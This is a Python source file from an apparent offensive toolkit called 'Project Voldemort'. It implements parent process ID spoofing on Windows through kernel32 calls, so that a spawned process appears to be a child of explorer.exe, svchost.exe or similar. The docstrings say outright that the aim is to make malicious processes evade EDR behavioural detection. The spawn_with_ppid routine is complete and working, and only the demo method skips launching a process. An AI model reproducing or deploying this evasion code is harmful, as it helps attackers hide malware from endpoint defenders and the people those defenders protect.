"""
Project Voldemort - PPID Spoofing
==================================
Demonstrates Parent Process ID Spoofing to evade behavioral detection.
Makes malicious processes appear to be spawned by legitimate system services.

EDUCATIONAL USE ONLY
"""

import ctypes
from ctypes import wintypes
import subprocess
import os

# ==================== STRUCTURES ====================

class STARTUPINFOEX(ctypes.Structure):
    _fields_ = [
        ("StartupInfo", subprocess.STARTUPINFO),
        ("lpAttributeList", ctypes.c_void_p)
    ]

class PROCESS_INFORMATION(ctypes.Structure):
    _fields_ = [
        ("hProcess", wintypes.HANDLE),
        ("hThread", wintypes.HANDLE),
        ("dwProcessId", wintypes.DWORD),
        ("dwThreadId", wintypes.DWORD)
    ]

# ==================== CONSTANTS ====================
EXTENDED_STARTUPINFO_PRESENT = 0x00080000
PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000
PROCESS_ALL_ACCESS = 0x1F0FFF
CREATE_NEW_CONSOLE = 0x00000010

# ==================== PPID SPOOFER ====================
class PPIDSpoofer:
    """
    Spawn a new process with a spoofed Parent Process ID.
    This makes the child process appear to be spawned by a different (legitimate) parent.
    
    Use case: Spawn cmd.exe under explorer.exe or services.exe to avoid suspicion.
    """
    
    def __init__(self):
        self.kernel32 = ctypes.windll.kernel32
    
    def get_process_id_by_name(self, process_name):
        """Find a process ID by name"""
        import subprocess
        try:
            result = subprocess.run(
                ['tasklist', '/FI', f'IMAGENAME eq {process_name}', '/FO', 'CSV', '/NH'],
                capture_output=True, text=True
            )
            lines = result.stdout.strip().split('\n')
            if lines and lines[0]:
                parts = lines[0].split(',')
                if len(parts) >= 2:
                    pid = int(parts[1].strip('"'))
                    return pid
        except:
            pass
        return None
    
    def find_parent_candidates(self):
        """Find suitable processes to use as fake parents"""
        candidates = {
            "explorer.exe": "Windows Explorer (User Shell)",
            "svchost.exe": "Service Host (System)",
            "RuntimeBroker.exe": "Runtime Broker (UWP)",
            "sihost.exe": "Shell Infrastructure Host",
            "taskhostw.exe": "Task Host Window"
        }
        
        found = {}
        for proc_name, description in candidates.items():
            pid = self.get_process_id_by_name(proc_name)
            if pid:
                found[proc_name] = {"pid": pid, "description": description}
        
        return found
    
    def spawn_with_ppid(self, target_exe, parent_pid):
        """
        Spawn a new process with a spoofed parent PID.
        The new process will appear as a child of parent_pid in process trees.
        """
        # Open the parent process
        h_parent = self.kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, parent_pid)
        if not h_parent:
            print(f"[-] Failed to open parent process {parent_pid}")
            return None
        
        print(f"[+] Opened parent process handle: {h_parent}")
        
        # Initialize the attribute list
        size = ctypes.c_size_t(0)
        self.kernel32.InitializeProcThreadAttributeList(None, 1, 0, ctypes.byref(size))
        
        attribute_list = (ctypes.c_byte * size.value)()
        
        if not self.kernel32.InitializeProcThreadAttributeList(
            ctypes.byref(attribute_list), 1, 0, ctypes.byref(size)
        ):
            print(f"[-] InitializeProcThreadAttributeList failed: {self.kernel32.GetLastError()}")
            return None
        
        # Update the attribute list with parent process
        h_parent_ptr = ctypes.c_void_p(h_parent)
        if not self.kernel32.UpdateProcThreadAttribute(
            ctypes.byref(attribute_list),
            0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
            ctypes.byref(h_parent_ptr),
            ctypes.sizeof(h_parent_ptr),
            None,
            None
        ):
            print(f"[-] UpdateProcThreadAttribute failed: {self.kernel32.GetLastError()}")
            return None
        
        print("[+] Attribute list configured with spoofed parent")
        
        # Prepare STARTUPINFOEX
        startup_info_ex = STARTUPINFOEX()
        startup_info_ex.StartupInfo.cb = ctypes.sizeof(STARTUPINFOEX)
        startup_info_ex.lpAttributeList = ctypes.addressof(attribute_list)
        
        process_info = PROCESS_INFORMATION()
        
        # Create the process with spoofed parent
        success = self.kernel32.CreateProcessW(
            None,
            target_exe,
            None,
            None,
            False,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
            None,
            None,
            ctypes.byref(startup_info_ex.StartupInfo),
            ctypes.byref(process_info)
        )
        
        if success:
            print(f"[+] Process created successfully!")
            print(f"    PID: {process_info.dwProcessId}")
            print(f"    Spoofed PPID: {parent_pid}")
            return process_info.dwProcessId
        else:
            print(f"[-] CreateProcessW failed: {self.kernel32.GetLastError()}")
            return None
    
    def demonstrate(self):
        """Demonstrate PPID spoofing"""
        print("=" * 60)
        print("  PROJECT VOLDEMORT - PPID Spoofing")
        print("  Parent Process ID Manipulation for Evasion")
        print("=" * 60 + "\n")
        
        # Find candidate parent processes
        print("[*] Scanning for suitable parent processes...")
        candidates = self.find_parent_candidates()
        
        if not candidates:
            print("[-] No suitable parent processes found")
            return
        
        print("[+] Found candidates:")
        for name, info in candidates.items():
            print(f"    {name} (PID: {info['pid']}) - {info['description']}")
        
        # Use explorer.exe as the fake parent (common choice)
        if "explorer.exe" in candidates:
            parent = candidates["explorer.exe"]
            print(f"\n[*] Using {parent['description']} (PID: {parent['pid']}) as fake parent")
            
            # Demo: Would spawn cmd.exe under explorer.exe
            print("\n[!] DEMO MODE: Not actually spawning process")
            print(f"    Would spawn: cmd.exe")
            print(f"    Real parent: This Python process (PID: {os.getpid()})")
            print(f"    Spoofed parent: explorer.exe (PID: {parent['pid']})")
            print("\n[*] In Task Manager/Process Explorer, the cmd.exe would")
            print("    appear as a child of explorer.exe, not Python!")


# ==================== MAIN ====================
if __name__ == "__main__":
    spoofer = PPIDSpoofer()
    spoofer.demonstrate()
    
    print("\n[*] Why PPID Spoofing Matters:")
    print("    - EDRs flag suspicious parent-child relationships")
    print("    - python.exe -> cmd.exe -> powershell.exe = SUSPICIOUS")
    print("    - explorer.exe -> cmd.exe = NORMAL (user opened terminal)")
    print("    - services.exe -> svchost.exe = NORMAL (system behavior)")
